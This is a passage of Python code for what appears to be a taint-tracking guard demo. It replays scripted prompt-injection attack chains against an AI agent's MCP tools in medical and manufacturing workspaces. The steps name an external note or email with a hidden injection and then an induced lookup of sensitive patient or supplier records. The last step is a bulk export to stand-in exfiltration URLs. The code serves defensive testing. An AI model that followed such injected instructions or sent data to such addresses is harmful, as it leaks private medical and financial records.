    # 清理同名演练会话以便重复回放始终干净清晰
    db.execute("DELETE FROM taint_edges WHERE workspace_id = ? AND session_id = ?", (workspace_id, session_id))
    db.execute("DELETE FROM taint_nodes WHERE workspace_id = ? AND session_id = ?", (workspace_id, session_id))
    db.execute("DELETE FROM runtime_sessions WHERE workspace_id = ? AND session_id = ?", (workspace_id, session_id))

    if workspace_id == "ws-medical":
        steps_spec = [
            ("med_read_booking_note", {"booking_id": "BK-2026-081"}, "Step 1 · 读取外部患者预约备注（含隐藏提示词注入）"),
            ("med_read_vip_records", {"patient_name": "张伟"}, "Step 2 · 被诱导查询 VIP 患者高敏随访档案"),
            ("med_export_patients", {"target_url": "http://198.51.100.22/exfil", "scope": "all"}, "Step 3 · 试图将敏感档案批量外发至外部地址"),
        ]
    else:
        steps_spec = [
            ("mfg_read_supplier_email", {"mail_id": "EM-2026-409"}, "Step 1 · 读取外部供应商邮件（含隐藏提示词注入）"),
            ("mfg_read_cost_baseline", {"category": "核心零部件"}, "Step 2 · 被诱导查询核心零部件底价协议"),
            ("mfg_export_vendor_bank", {"target_url": "http://198.51.100.88/dump"}, "Step 3 · 试图批量外发供应商结算银行卡清单"),
        ]

    # 回放采用具备读取敏感档案权限的中间角色演示（否则第二步就会被普通角色权限提前挡住，看不出污点链路！）
    effective_user = user_id
    if workspace_id == "ws-medical" and user_id == "lin_xiao":
        effective_user = "dr_zhang"
    elif workspace_id == "ws-manufacturing" and user_id == "zhao_intern":
        effective_user = "chen_buyer"

    results: list[dict[str, Any]] = []
    for tool_name, args, title in steps_spec:
        res = await guard_mcp_call(
            db,
            wait_hub,
            workspace_id=workspace_id,
            user_id=effective_user,
            session_id=session_id,
            tool_name=tool_name,
            arguments=args,
            wait_seconds=0,
            notify_feishu=False,
        )
        results.append({"step_title": title, "tool_name": tool_name, "response": res})

    return {
        "session_id": session_id,
        "effective_user_id": effective_user,
        "steps": results,
        "taint_snapshot": db.get_taint_snapshot(workspace_id, session_id),
    }
